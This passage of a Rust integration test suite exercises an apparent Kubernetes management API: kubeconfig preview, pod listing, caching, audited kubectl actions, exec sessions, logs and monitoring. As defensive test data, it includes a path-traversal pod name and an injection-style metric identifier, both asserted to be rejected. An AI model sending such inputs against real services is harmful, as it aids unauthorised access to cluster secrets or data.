        Some(serde_json::json!({"name": "p", "kubeconfig_yaml": pasted_kubeconfig("t")})),
    )
    .await;
    assert_eq!(st, StatusCode::CREATED, "{t}");
    assert_eq!(
        cluster_events(&mut rx),
        vec![(imported["id"].as_str().unwrap().to_string(), false)]
    );

    let (st, _, _) = call(&ctx, &user, "DELETE", &format!("/k8s/clusters/{id}"), None).await;
    assert_eq!(st, StatusCode::NO_CONTENT);
    assert_eq!(cluster_events(&mut rx), vec![(id.clone(), true)]);

    // A refused write announces nothing.
    let (st, _, _) = call(
        &ctx,
        &user,
        "PATCH",
        &format!("/k8s/clusters/{}", imported["id"].as_str().unwrap()),
        Some(serde_json::json!({"kubeconfig_yaml": "a: [b"})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    assert!(cluster_events(&mut rx).is_empty());
}

#[tokio::test]
async fn preview_lists_the_contexts_of_an_unsaved_kubeconfig() {
    let (ctx, user) = TestCtx::new().await;
    let yaml = pasted_kubeconfig("preview-secret-token-3333");
    let (st, body, t) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/discover",
        Some(serde_json::json!({"kubeconfig_yaml": yaml})),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    let names: Vec<&str> = body["contexts"]
        .as_array()
        .unwrap()
        .iter()
        .map(|c| c["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, ["kind-kind", "prod"]);
    assert_eq!(body["contexts"][0]["current"], true);
    assert!(!t.contains("preview-secret-token"), "{t}");
    // Nothing is written for a preview.
    assert!(!ctx.data_dir.path().join("kube").exists());

    // A file path works too (the user's own file, read in place).
    let file = ctx.user_dir.path().join("rotated.yaml");
    std::fs::write(&file, &yaml).unwrap();
    let (st, body, t) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/discover",
        Some(serde_json::json!({"kubeconfig_path": file.to_string_lossy()})),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(body["contexts"].as_array().unwrap().len(), 2);
    assert!(!t.contains("preview-secret-token"), "{t}");

    for bad in [
        serde_json::json!({}),
        serde_json::json!({"kubeconfig_yaml": yaml, "kubeconfig_path": file.to_string_lossy()}),
        serde_json::json!({"kubeconfig_yaml": "a: [b"}),
        serde_json::json!({"kubeconfig_path": "/definitely/not/here.yaml"}),
    ] {
        let (st, _, t) = call(&ctx, &user, "POST", "/k8s/discover", Some(bad)).await;
        assert_eq!(st, StatusCode::BAD_REQUEST, "{t}");
    }
}

#[tokio::test]
async fn test_endpoint_uses_base_args_and_reports_server_version() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, body, t) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/test"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(body["ok"], true);
    assert_eq!(body["server_version"], "v1.29.5");
    assert!(body["message"].as_str().unwrap().contains("kind-kind"));
    // Other tests and capability probes append to the same process-wide log.
    // Assert this fixture's exact test command, independently of their order.
    let expected = format!(
        "--kubeconfig {} --context kind-kind version -o json --request-timeout=8s",
        c["kubeconfig_path"].as_str().unwrap()
    );
    assert!(
        argv_log().contains(&expected),
        "missing test command: {expected}"
    );
    let (_, got, _) = call(&ctx, &user, "GET", &format!("/k8s/clusters/{id}"), None).await;
    assert!(
        got.get("last_used_at").is_some(),
        "a successful test bumps last_used_at"
    );
}

#[tokio::test]
async fn capabilities_probe_is_cached_until_refresh() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    // The argv log is shared by every test in this binary, so count only the
    // probes issued against THIS cluster's kubeconfig.
    let mine = format!("--kubeconfig {} ", c["kubeconfig_path"].as_str().unwrap());
    let probes = || {
        argv_log()
            .iter()
            .filter(|l| l.starts_with(&mine) && l.contains("api-resources"))
            .count()
    };
    let (st, caps, t) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/capabilities"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(caps["server_version"], "v1.29.5");
    assert_eq!(caps["metrics_server"], true);
    assert_eq!(caps["argo_rollouts"], true);
    assert_eq!(caps["argocd"], true);
    assert_eq!(probes(), 1);
    let (_, again, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/capabilities"),
        None,
    )
    .await;
    assert_eq!(again["checked_at"], caps["checked_at"], "served from cache");
    assert_eq!(probes(), 1);
    let (_, fresh, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/capabilities?refresh=true"),
        None,
    )
    .await;
    assert_eq!(probes(), 2);
    assert_eq!(fresh["metrics_server"], true);
    let (_, got, _) = call(&ctx, &user, "GET", &format!("/k8s/clusters/{id}"), None).await;
    assert_eq!(
        got["capabilities"]["argocd"], true,
        "cache is visible on the cluster row"
    );
}

#[tokio::test]
async fn resources_pods_are_normalised_and_merged_with_metrics() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, body, t) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/resources?kind=pods&ns=shop&label=app%3Dweb"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(body["kind"], "pods");
    assert_eq!(body["has_metrics"], true);
    let items = body["items"].as_array().unwrap();
    assert_eq!(items.len(), 7);
    let web = items
        .iter()
        .find(|r| r["name"] == "web-5d4c-abcde")
        .unwrap();
    assert_eq!(web["status"], "Running");
    assert_eq!(web["health"], "ok");
    assert_eq!(web["ready"], "2/2");
    assert_eq!(web["cpu"], 252);
    let crash = items.iter().find(|r| r["name"] == "worker-crash").unwrap();
    assert_eq!(crash["status"], "CrashLoopBackOff");
    assert_eq!(crash["health"], "bad");
    // The cache test also reads shop's pod metrics. Match this cluster's
    // complete command each time, including after the second request.
    let assert_ran = |command: &str| {
        let expected = format!(
            "--kubeconfig {} --context kind-kind --request-timeout 20s {command}",
            c["kubeconfig_path"].as_str().unwrap()
        );
        assert!(argv_log().contains(&expected), "missing {expected}");
    };
    assert_ran("get pods -o json -n shop -l app=web");
    assert_ran("get --raw /apis/metrics.k8s.io/v1beta1/namespaces/shop/pods");

    // Free-text filter + all namespaces.
    let (_, body, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/resources?kind=pods&q=crash"),
        None,
    )
    .await;
    assert_eq!(body["items"].as_array().unwrap().len(), 1);
    assert_ran("get pods -o json -A");

    // Unknown kind ⇒ 400.
    let (st, _, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/resources?kind=widgets"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    // Unknown cluster ⇒ 404.
    let (st, _, _) = call(
        &ctx,
        &user,
        "GET",
        "/k8s/clusters/nope/resources?kind=pods",
        None,
    )
    .await;
    assert_eq!(st, StatusCode::NOT_FOUND);
}

/// perf R1 — a REAL conditional GET (the e2e one is mocked): the second
/// list is a cache MISS (a fresh kubectl run, rows normalised ≥ 1 s later so
/// every `age_seconds` differs — the bug that kept the version moving) and
/// must still answer `304` with no body for the `If-None-Match` echo.
#[tokio::test]
async fn resources_list_is_304_for_an_unchanged_list_across_a_cache_miss() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let uri = format!("/k8s/clusters/{id}/resources?kind=pods&ns=shop");
    let mine = format!(
        "--kubeconfig {} --context kind-kind --request-timeout 20s get pods -o json -n shop",
        c["kubeconfig_path"].as_str().unwrap()
    );
    let lists = || argv_log().iter().filter(|l| **l == mine).count();
    let app =
        || otto_k8s::api_router(Arc::new(ctx.clone())).layer(Extension(AuthUser(user.clone())));
    let get = |inm: Option<String>| {
        let mut req = Request::builder().method("GET").uri(uri.clone());
        if let Some(v) = inm {
            req = req.header("if-none-match", v);
        }
        app().oneshot(req.body(Body::empty()).unwrap())
    };
    let first = get(None).await.unwrap();
    assert_eq!(first.status(), StatusCode::OK);
    let etag = first.headers()["etag"].to_str().unwrap().to_string();
    let body: serde_json::Value =
        serde_json::from_slice(&first.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(format!("\"{}\"", body["version"].as_str().unwrap()), etag);
    let web = body["items"]
        .as_array()
        .unwrap()
        .iter()
        .find(|r| r["name"] == "web-5d4c-abcde")
        .unwrap();
    assert!(web["created_at"].is_i64(), "{web}");
    assert_eq!(lists(), 1);

    // As a poll after the TTL would: drop the cached answer, let the clock
    // move past a second, list again.
    otto_k8s::list_cache::forget_cluster(id);
    tokio::time::sleep(std::time::Duration::from_millis(1100)).await;
    let second = get(Some(etag.clone())).await.unwrap();
    assert_eq!(lists(), 2, "the second request re-listed (no cache hit)");
    assert_eq!(second.status(), StatusCode::NOT_MODIFIED);
    assert_eq!(second.headers()["etag"].to_str().unwrap(), etag);
    let bytes = second.into_body().collect().await.unwrap().to_bytes();
    assert!(bytes.is_empty(), "304 carries no body");

    // A stale tag still gets the full list.
    let third = get(Some("\"0000000000000000\"".into())).await.unwrap();
    assert_eq!(third.status(), StatusCode::OK);
    assert_eq!(lists(), 2, "served from the cache inside the TTL");
}

/// perf R3 — while a console lists, the cluster's GET-only list gateway
/// pages the collection straight off the API server (`limit` + `continue`):
/// no `kubectl get -o json` per list, one proxy process reused across lists,
/// and metrics through the same gateway.
#[tokio::test]
async fn resources_list_pages_through_the_list_gateway() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster_at(&ctx, &user, kubeconfig_named(&ctx, "gw-kube.yaml")).await;
    let id = c["id"].as_str().unwrap();
    let mine = format!("--kubeconfig {} ", c["kubeconfig_path"].as_str().unwrap());
    let proxy_log = || {
        std::fs::read_to_string(fake().bin.join("proxy.log"))
            .unwrap_or_default()
            .lines()
            .map(str::to_string)
            .collect::<Vec<_>>()
    };
    let pages_before = proxy_log()
        .iter()
        .filter(|l| l.starts_with("/api/v1/namespaces/shop/pods?"))
        .count();
    for round in 0..2 {
        let (st, body, t) = call(
            &ctx,
            &user,
            "GET",
            &format!("/k8s/clusters/{id}/resources?kind=pods&ns=shop"),
            None,
        )
        .await;
        assert_eq!(st, StatusCode::OK, "{t}");
        let items = body["items"].as_array().unwrap();
        assert_eq!(items.len(), 7, "both pages merged: {body}");
        assert_eq!(body["has_metrics"], true);
        let web = items
            .iter()
            .find(|r| r["name"] == "web-5d4c-abcde")
            .unwrap();
        assert_eq!(web["cpu"], 252, "metrics via the gateway");
        assert_eq!(web["ready"], "2/2");
        if round == 0 {
            otto_k8s::list_cache::forget_cluster(id);
        }
    }
    let mine_lines: Vec<String> = argv_log()
        .into_iter()
        .filter(|l| l.contains(&mine))
        .collect();
    assert_eq!(
        count_lines(&mine_lines, " proxy "),
        1,
        "one gateway, reused: {mine_lines:#?}"
    );
    assert_eq!(
        count_lines(&mine_lines, " get pods "),
        0,
        "no kubectl list: {mine_lines:#?}"
    );
    assert_eq!(
        count_lines(&mine_lines, "metrics.k8s.io/v1beta1/namespaces"),
        0,
        "{mine_lines:#?}"
    );
    let log = proxy_log();
    let pages: Vec<&String> = log
        .iter()
        .filter(|l| l.starts_with("/api/v1/namespaces/shop/pods?"))
        .collect();
    assert_eq!(pages.len() - pages_before, 4, "2 lists × 2 pages: {log:#?}");
    assert!(log
        .iter()
        .any(|l| l == "/api/v1/namespaces/shop/pods?limit=500"));
    assert!(log
        .iter()
        .any(|l| l == "/api/v1/namespaces/shop/pods?limit=500&continue=page-2"));
    assert!(otto_k8s::list_gateway::running() >= 1);
}

/// `GET …/metrics?ns=&pod=` asks metrics-server for that ONE pod.
#[tokio::test]
async fn metrics_for_one_pod_hits_the_single_pod_path() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, body, t) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/metrics?ns=shop&pod=web-5d4c-abcde"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(body["available"], true, "{body}");
    assert!(argv_log().iter().any(|l| l.contains(&format!(
        "--kubeconfig {} ",
        c["kubeconfig_path"].as_str().unwrap()
    )) && l
        .ends_with("get --raw /apis/metrics.k8s.io/v1beta1/namespaces/shop/pods/web-5d4c-abcde")));
    let (st, _, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/metrics?ns=shop&pod=..%2F..%2Fsecrets"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
}

#[tokio::test]
async fn forbidden_namespace_maps_to_403() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, body, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/resources?kind=pods&ns=forbidden"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::FORBIDDEN);
    assert_eq!(body["code"], "forbidden");
    assert!(
        body["message"].as_str().unwrap().contains("cluster RBAC:"),
        "{body}"
    );
}

#[tokio::test]
async fn secrets_rows_carry_no_values() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, _, text) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/resources?kind=secrets&ns=shop"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    assert!(text.contains("\"keys\":\"password,username\""), "{text}");
    assert!(
        !text.contains("aHVudGVyMg=="),
        "secret values must never be serialised"
    );
}

#[tokio::test]
async fn actions_run_kubectl_and_are_audited() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, body, t) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/actions"),
        Some(serde_json::json!({"action": "restart", "kind": "deployments", "ns": "shop", "name": "web"})),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(body["ok"], true);
    assert_eq!(body["output"], "deployment.apps/web restarted");
    assert!(argv_log()
        .iter()
        .any(|l| l.ends_with("rollout restart deployments/web -n shop")));

    // Destructive without the typed confirm ⇒ 400, still audited.
    let (st, _, t) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/actions"),
        Some(serde_json::json!({"action": "delete_pod", "kind": "pods", "ns": "shop", "name": "web-1"})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    assert!(t.contains("confirm_name"), "{t}");

    // rollout_status tolerates kubectl's non-zero "not finished yet".
    let (st, body, _) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/actions"),
        Some(serde_json::json!({"action": "rollout_status", "kind": "deployments", "ns": "shop", "name": "web"})),
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(body["ok"], false);
    assert!(body["output"]
        .as_str()
        .unwrap()
        .contains("Waiting for deployment"));

    let rows: Vec<(String, String)> = sqlx::query_as(
        "SELECT action, detail FROM audit_log WHERE action LIKE 'k8s.action.%' ORDER BY ts, id",
    )
    .fetch_all(&ctx.pool)
    .await
    .unwrap();
    assert_eq!(rows.len(), 3, "{rows:?}");
    assert_eq!(rows[0].0, "k8s.action.restart");
    let d: serde_json::Value = serde_json::from_str(&rows[0].1).unwrap();
    assert_eq!(d["ok"], true);
    assert_eq!(d["name"], "web");
    assert_eq!(rows[1].0, "k8s.action.delete_pod");
    let d: serde_json::Value = serde_json::from_str(&rows[1].1).unwrap();
    assert_eq!(d["ok"], false);
    assert!(d["error"]
        .as_str()
        .unwrap()
        .contains("confirmation required"));
}

#[tokio::test]
async fn exec_spawns_a_k8s_session_with_the_contract_argv() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, body, t) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/exec"),
        Some(serde_json::json!({"workspace_id": "ws1", "ns": "shop", "pod": "web-1", "container": "web"})),
    )
    .await;
    assert_eq!(st, StatusCode::CREATED, "{t}");
    assert_eq!(body["id"], "sess-1");
    let (provider, spec, title, meta) = ctx.recorder.last.lock().unwrap().clone().unwrap();
    assert_eq!(provider, "k8s");
    assert_eq!(title, "web-1 · shop");
    assert_eq!(meta.unwrap()["k8s"]["pod"], "web-1");
    assert_eq!(
        spec.program,
        fake().bin.join("kubectl").to_string_lossy().as_ref()
    );
    assert_eq!(
        spec.args,
        vec![
            "--kubeconfig",
            c["kubeconfig_path"].as_str().unwrap(),
            "--context",
            "kind-kind",
            "-n",
            "shop",
            "exec",
            "-it",
            "web-1",
            // One `--flag=value` token so a container name can never be read
            // as a separate flag; it stays BEFORE `--`, after which kubectl
            // takes everything as the container command.
            "--container=web",
            "--",
            "sh",
            "-c",
            otto_k8s::sessions::DEFAULT_SHELL
        ]
    );
    let n: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM audit_log WHERE action = 'k8s.exec'")
        .fetch_one(&ctx.pool)
        .await
        .unwrap();
    assert_eq!(n, 1);

    // k9s is not on the fake PATH ⇒ 400 "not installed".
    let (st, _, t) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/k9s"),
        Some(serde_json::json!({"workspace_id": "ws1"})),
    )
    .await;
    if install_has_real_k9s() {
        assert_eq!(st, StatusCode::CREATED, "{t}");
    } else {
        assert_eq!(st, StatusCode::BAD_REQUEST, "{t}");
        assert!(t.contains("k9s not installed"), "{t}");
    }
}

/// S6-304: an agent session's credential opens neither a shell nor k9s, and
/// the refusal is audited like an opened session.
#[tokio::test]
async fn an_agent_credential_cannot_open_a_shell_or_k9s_and_it_is_audited() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let agent = otto_core::auth::RequestCredential {
        agent: true,
        root_withheld: false,
    };
    let (st, _, t) = call_as(
        agent,
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/exec"),
        Some(serde_json::json!({"workspace_id": "ws1", "ns": "shop", "pod": "web-1"})),
    )
    .await;
    assert_eq!(st, StatusCode::FORBIDDEN, "{t}");
    let (st, _, t) = call_as(
        agent,
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/k9s"),
        Some(serde_json::json!({"workspace_id": "ws1"})),
    )
    .await;
    assert_eq!(st, StatusCode::FORBIDDEN, "{t}");
    assert!(
        ctx.recorder.last.lock().unwrap().is_none(),
        "nothing spawned"
    );
    let rows: Vec<(String, String)> = sqlx::query_as(
        "SELECT action, detail FROM audit_log WHERE action IN ('k8s.exec', 'k8s.k9s') ORDER BY ts, id",
    )
    .fetch_all(&ctx.pool)
    .await
    .unwrap();
    assert_eq!(rows.len(), 2, "{rows:?}");
    for (action, detail) in rows {
        let d: serde_json::Value = serde_json::from_str(&detail).unwrap();
        assert_eq!(d["ok"], false, "{action}");
        assert!(
            d["error"].as_str().unwrap().contains("agent session"),
            "{action}: {d}"
        );
    }
}

/// The k9s branch depends on the developer machine (brew may have k9s).
fn install_has_real_k9s() -> bool {
    otto_k8s::install::locate(otto_k8s::Tool::K9s, Path::new("/nonexistent")).is_some()
}

#[tokio::test]
async fn logs_endpoint_returns_text_and_streams_when_following() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, _, text) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/pods/shop/web-1/logs?tail=50&container=web"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(text.trim(), "{}", "fake kubectl echoes {{}} for logs");
    // Options are single `--flag=value` tokens, the pod name follows `--`, and
    // a one-shot read is capped server-side by `--limit-bytes`.
    let one_shot = format!(
        "--request-timeout 20s logs --namespace=shop --container=web --tail=50 \
         --limit-bytes={} -- web-1",
        otto_k8s::logs::LOGS_CAP
    );
    assert!(
        argv_log().iter().any(|l| l.ends_with(&one_shot)),
        "{:?}",
        argv_log()
    );
    let (st, _, text) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/pods/shop/web-1/logs?follow=true&timestamps=true"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(text.trim(), "{}");
    let follow = argv_log()
        .into_iter()
        .rev()
        .find(|l| l.contains(" logs "))
        .unwrap();
    assert!(
        follow.ends_with(
            "--context kind-kind logs --namespace=shop --tail=500 --timestamps -f -- web-1"
        ),
        "{follow}"
    );
    assert!(
        !follow.contains("--request-timeout"),
        "streams carry no request timeout"
    );
}

// ---------------------------------------------------------------------------
// Monitoring routes
// ---------------------------------------------------------------------------

fn monitor_cfg(enabled: bool, interval: u32) -> serde_json::Value {
    serde_json::json!({
        "enabled": enabled,
        "interval_secs": interval,
        "namespaces": [],
        "probes": [{
            "name": "info", "port": 9000, "path": "/actuator/info", "format": "json",
            "mappings": [{"field": "memory_stats.sys", "metric": "mem_sys_bytes", "unit": "bytes_human"}]
        }, {
            "name": "health", "port": 9000, "path": "/actuator/health", "format": "health"
        }],
        "exclusions": [{"kind": "pod", "match": "old-*"}],
        "transport": "auto",
        "concurrency": 4,
        "retention_days": 7
    })
}

#[tokio::test]
async fn monitor_put_validates_and_persists() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();

    let (st, body, text) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/monitor"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["config"]["enabled"], false);
    assert!(body["status"].is_null());
    assert!(body["presets"].as_array().unwrap().len() >= 3);

    let (st, body, _) = call(
        &ctx,
        &user,
        "PUT",
        &format!("/k8s/clusters/{id}/monitor"),
        Some(monitor_cfg(true, 5)),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    assert_eq!(body["code"], "invalid");
    assert!(body["message"].as_str().unwrap().contains("interval_secs"));

    let (st, body, text) = call(
        &ctx,
        &user,
        "PUT",
        &format!("/k8s/clusters/{id}/monitor"),
        Some(monitor_cfg(true, 60)),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["config"]["enabled"], true);
    assert_eq!(
        body["config"]["probes"][0]["mappings"][0]["unit"],
        "bytes_human"
    );
    assert_eq!(body["config"]["exclusions"][0]["kind"], "pod");

    let (st, body, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/monitor"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(body["config"]["enabled"], true);
    assert_eq!(body["config"]["retention_days"], 7);
}

#[tokio::test]
async fn monitor_enabling_without_sink_is_409() {
    let (ctx, user) = TestCtx::with_sink(false).await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, body, _) = call(
        &ctx,
        &user,
        "PUT",
        &format!("/k8s/clusters/{id}/monitor"),
        Some(monitor_cfg(true, 60)),
    )
    .await;
    assert_eq!(st, StatusCode::CONFLICT);
    assert_eq!(body["code"], "conflict");
    // Saving it disabled is fine without ClickHouse.
    let (st, _, text) = call(
        &ctx,
        &user,
        "PUT",
        &format!("/k8s/clusters/{id}/monitor"),
        Some(monitor_cfg(false, 60)),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
}

#[tokio::test]
async fn monitor_overview_rejects_bad_window_and_lists_clusters() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let (st, _, _) = call(&ctx, &user, "GET", "/k8s/monitor/overview?window=1y", None).await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    let (st, body, text) = call(&ctx, &user, "GET", "/k8s/monitor/overview?window=6h", None).await;
    assert_eq!(st, StatusCode::OK, "{text}");
    let rows = body.as_array().unwrap();
    assert_eq!(rows.len(), 1);
    assert_eq!(rows[0]["cluster"]["id"], c["id"]);
    assert_eq!(rows[0]["enabled"], false);
    assert_eq!(rows[0]["health"], "off");
}

#[tokio::test]
async fn monitor_series_rejects_bad_ident() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, body, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/monitor/series?metric=x;drop&window=1h"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    assert_eq!(body["code"], "invalid");
    let (st, body, text) = call(
        &ctx,
        &user,
        "GET",
        &format!(
            "/k8s/clusters/{id}/monitor/series?metric=http_requests_total&workload=web&window=1h"
        ),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["kind"], "rate");
    assert!(body["points"].as_array().unwrap().is_empty());
}

#[tokio::test]
async fn monitor_run_now_sweeps_pods_and_writes_samples() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap();
    let (st, _, text) = call(
        &ctx,
        &user,
        "PUT",
        &format!("/k8s/clusters/{id}/monitor"),
        Some(monitor_cfg(true, 60)),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");

    let (st, body, text) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/monitor/run"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["pods_seen"], 7, "{body}");
    assert!(body["last_ok_at"].is_string(), "{body}");
    assert_eq!(body["metrics_server"], "ok");
    // The fake kubectl answers every unknown argv with `{}` and exit 0, so the
    // proxy probe "succeeds" and the auto transport picks it.
    assert_eq!(body["transport_used"], "proxy");
    assert!(
        body.get("snapshot").is_none(),
        "snapshot is never serialised"
    );

    let inserts = ctx.sink.inserts.lock().unwrap().clone();
    let samples: Vec<&str> = inserts
        .iter()
        .filter(|(t, _)| t == "k8s_samples")
        .flat_map(|(_, nd)| nd.lines())
        .collect();
    assert!(samples
        .iter()
        .any(|l| l.contains("\"metric\":\"restarts_total\"")));
    assert!(
        samples
            .iter()
            .any(|l| l.contains("\"metric\":\"cpu_millis\"")),
        "metrics-server merged"
    );
    assert!(
        samples.iter().any(|l| l.contains("\"metric\":\"up\"")),
        "health probe"
    );
    assert!(samples
        .iter()
        .all(|l| l.contains(&format!("\"cluster_id\":\"{id}\""))));
    // Excluded pod (old-*) is swept but never scraped.
    assert!(!samples
        .iter()
        .any(|l| l.contains("old-terminating") && l.contains("\"metric\":\"up\"")));
    let execs = ctx.sink.execs.lock().unwrap().clone();
    assert!(execs
        .iter()
        .any(|q| q.contains("CREATE TABLE IF NOT EXISTS k8s_samples")));

    let (st, body, _) = call(
        &ctx,
        &user,
        "GET",
        &format!("/k8s/clusters/{id}/monitor"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(body["status"]["pods_seen"], 7);

    // Second run diffs against the stored snapshot: no restarts, no churn.
    let (st, _, _) = call(
        &ctx,
        &user,
        "POST",
        &format!("/k8s/clusters/{id}/monitor/run"),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::OK);
    let inserts = ctx.sink.inserts.lock().unwrap().clone();
    let churn = inserts
        .iter()
        .filter(|(t, _)| t == "k8s_events")
        .flat_map(|(_, nd)| nd.lines())
        .filter(|l| l.contains("\"kind\":\"churn\"") || l.contains("\"kind\":\"restart\""))
        .count();
    assert_eq!(churn, 0);
}

/// `n` synthetic running pods in namespace `bigfleet`, 20 per Deployment.
fn big_pods_json(n: usize) -> String {
    let items: Vec<serde_json::Value> = (0..n)
        .map(|i| {
            let w = i / 20;
            serde_json::json!({
                "apiVersion": "v1", "kind": "Pod",
                "metadata": {
                    "name": format!("api-{w:03}-5d4c-{i:05}"), "namespace": "bigfleet",
                    "uid": format!("u-{i}"), "resourceVersion": format!("{}", 1000 + i),
                    "creationTimestamp": "2026-09-01T10:00:00Z",
                    "labels": { "app": format!("api-{w:03}"), "pod-template-hash": "5d4c" },
                    "ownerReferences": [{ "kind": "ReplicaSet", "name": format!("api-{w:03}-5d4c"), "controller": true }]
                },
                "spec": {
                    "containers": [{ "name": "api", "image": "registry/api:1.0.0",
                                     "ports": [{ "containerPort": 9000 }] }],
                    "nodeName": format!("ip-10-0-{}-5", i % 50)
                },
                "status": {
                    "phase": "Running", "podIP": format!("10.1.{}.{}", i / 250, i % 250),
                    "containerStatuses": [{ "name": "api", "ready": true, "restartCount": 0,
                                            "state": { "running": { "startedAt": "2026-09-01T10:00:05Z" } } }]
                }
            })
        })
        .collect();
    serde_json::json!({ "items": items }).to_string()
}

/// perf R4 — the collector at 2,000 pods: kubectl spawns stay per-namespace
/// (never per-pod), each pod's status is written once per cycle and a cycle
/// fits a wall-time budget. (Probe scraping at scale is the pool test in
/// `scrape.rs` plus the gateway; this bounds sweep → classify → write.)
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn monitor_cycle_at_2k_pods_fits_the_spawn_and_time_budget() {
    const PODS: usize = 2_000;
    let big = fake().bin.join("big_pods.json");
    let tmp = fake()
        .bin
        .join(format!("big_pods.{}.tmp", otto_core::new_id()));
    std::fs::write(&tmp, big_pods_json(PODS)).unwrap();
    std::fs::rename(&tmp, &big).unwrap();
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
